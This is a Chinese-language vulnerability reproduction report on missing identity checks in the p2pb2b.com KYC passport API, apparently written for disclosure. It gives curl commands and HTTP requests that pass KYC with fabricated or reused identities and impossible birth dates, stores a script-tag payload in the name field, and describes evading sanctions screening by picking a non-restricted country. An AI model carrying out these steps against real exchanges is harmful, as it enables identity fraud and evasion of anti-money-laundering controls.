# p2pb2b.com KYC passport 逻辑校验缺失（身份唯一性 + 合理性）

## 结论
`POST /v2/kyc/passport` 对身份数据只做**语法级**校验：
- 必填
- birth_date 必须 `Y-m-d`
- citizenship_country / residence_country 必须在国家码白名单内且不在 26 国受限/制裁名单

**没有任何**：
- 身份唯一性 / 跨账号去重（同一自然人身份可无限次通过）
- 生日合理性（未来日期、126 岁均可）
- 姓名/字符白名单（`<script>`、控制符原样入库）
- 证件/地址核验（纯用户自述，自动 approved）

影响：任意人可用编造身份把账号升到 `kycLevel=1`，解锁法币入金（`/v2/buy-crypto/form` 200）与交易校验；AML/制裁筛查实际只需在表单里选一个非受限国即可绕过。

## 前置条件
1. 两个（或更多）已登录、邮箱已确认的普通账号，初始 `kycLevel=0`、`passport.submitted=false`。
2. 每个账号：会话 Cookie + `GET /v2/user/info` 返回的 `_token`，作为 `X-CSRF-TOKEN` 请求头。
3. 必须直连：`requests(trust_env=False)` 或 `curl --noproxy '*'`（经代理到 p2pb2b 会 TLS 挂断，造成假阴性）。
4. 所有请求带 `Accept: application/json` 与 `Content-Type: application/json`。

## 侦察 / 基线
```bash
# 匿名可读的受限国名单（阴性对照的依据）
curl -sS --noproxy '*' -A "$UA" https://p2pb2b.com/v2/not-allowed-countries
# 期望 26 国：AF,BY,BI,CF,TD,CD,CU,CI,ER,ET,GN,HT,IR,IQ,KP,LR,LY,MM,PS,RU,SO,SD,SY,US,YE,ZW

# 账号A 基线：已通过的 passport 与状态
curl -sS --noproxy '*' -A "$UA" -b "$COOKIE" \
  -H 'Accept: application/json' https://p2pb2b.com/v2/kyc/passport
curl -sS --noproxy '*' -A "$UA" -b "$COOKIE" \
  -H 'Accept: application/json' https://p2pb2b.com/v2/kyc/status
curl -sS --noproxy '*' -A "$UA" -b "$COOKIE" \
  -H 'Accept: application/json' https://p2pb2b.com/v2/settings/general
```

## 利用 / 复现步骤

### 1) 跨账号复用同一身份（核心判据）
账号A 已用编造身份通过（记录基线），在**全新账号C**上用完全相同的字段再提交：

```http
POST /v2/kyc/passport HTTP/1.1
Host: p2pb2b.com
Cookie: <账号C 会话>
X-CSRF-TOKEN: <账号C 的 _token>
Accept: application/json
Content-Type: application/json

{"first_name":"Zed","last_name":"Qatester","birth_date":"1988-08-08","citizenship_country":"DE","residence_country":"DE"}
```
期望：
```
HTTP 200 {"response":{"submitted":true},"status":200}
```
随后立即成为：
```
GET /v2/kyc/status      -> passport.approved=true
GET /v2/settings/general-> kycLevel=1
GET /v2/buy-crypto/form -> 200
```
同一组身份在两个账号上各自 approved ⇒ **无跨账号唯一性/去重校验**。

### 2) 生日合理性缺失
```http
POST /v2/kyc/passport
{"first_name":"Fut","last_name":"Test","birth_date":"2099-01-01","citizenship_country":"DE","residence_country":"DE"}
```
→ `200 {"response":{"submitted":true}}`，随后 `approved=true`、`kycLevel=1`。
再换 `"birth_date":"1900-01-01"`（126 岁）同样通过，`GET /v2/kyc/passport` 回显 `1900-01-01 00:00:00.000000`。
⇒ 无年龄上下限、无未来日期校验。

### 3) 姓名无字符白名单 / 无转义
```http
POST /v2/kyc/passport
{"first_name":"<script>alert(1)</script>","last_name":"\u0000\u0001Test","birth_date":"1985-05-05","citizenship_country":"DE","residence_country":"DE"}
```
→ `200 submitted=true`，`approved=true`；`GET /v2/kyc/passport` **原样回显**该字符串。
⇒ 存储层无过滤。后台合规面板若直接渲染即存在存储型 output encoding validation 风险（**渲染面未取得，勿直接报 XSS**）。

### 4) 阴性对照（证明校验只覆盖语法/国家，不覆盖唯一性与合理性）
- 受限国（新账号D，未提交过）：`IR/IR`、`KP/KP`、`SY/SY`、`CU/CU`、`US/US`、`RU/RU`，以及单字段越界 `DE+IR`、`IR+DE`
  → 全部 `200 {"status":422,"errors":{"country":["frontendServerSide.kyc.validation.notAllowedCountry"]}}`
  ⇒ 受限国筛查**确实生效**，但纯靠用户自选，无证件核验时可自选任意非受限国通过，AML 效力有限。
- 语法校验仍在：
  - `birth_date` = `not-a-date` / 数字 `19850505` → 422 `The birth date does not match the format Y-m-d.`
  - 空/纯空格姓名 → 422 required
  - `citizenship_country=ZZ` → 422 invalid
- 单账号重提不同身份：`200 {"status":400,"errors":{"form":["Passport is already exists!"]}}`（不可覆盖，单账号单证件）。

## 判据（缺一不算成立）
1. 第二个账号提交与第一个账号**完全相同**的身份 → `submitted=true` **且** `passport.approved=true` **且** `kycLevel` 由 0 升到 1 **且** `/v2/buy-crypto/form=200`。
2. 未来/异常生日（如 2099-01-01、1900-01-01）同样走完 approved → kycLevel=1。
3. 受限国必须做阴性对照 422，否则无法区分「校验缺失」与「接口根本没做校验/环境不对」。

## 失败常见原因
- Cookie 与 `X-CSRF-TOKEN` 来自不同账号 → 419/401。
- 经过系统代理/记录代理 → TLS 挂断或连接重置，看起来像目标不可达。
- 账号 passport 已提交 → 400 "Passport is already exists!"，换新账号。
- 国家码写成 `ZZ` 或其他无效值 → 422 invalid，不要误判为筛查绕过失败。
- 只看 `submitted=true` 未回读 `kyc/status` 与 `settings/general` → 可能把「已提交待审」误当「自动过审」。

## 业务影响与边界
- 已实测：`/v2/buy-crypto/form`（42 法币币种 + Simplex 表单）、`/v2/balance/deposit/<fiat>` 已过 KYC 门；`/v2/order` 可达交易校验。
- `kycLevel=1` **不会**提升加密提现额度（`/v2/withdrawn_within_24_hours` 的 `withdrawLimitRemainder` 仍为 1000）。
- 本漏洞本质是「表单自述 + 自动过审」，对同类交易所可套用同一套判据：唯一性（跨账号复用）、合理性（日期/年龄）、字符白名单（存储回显）、受限国阴性对照四条并行验证。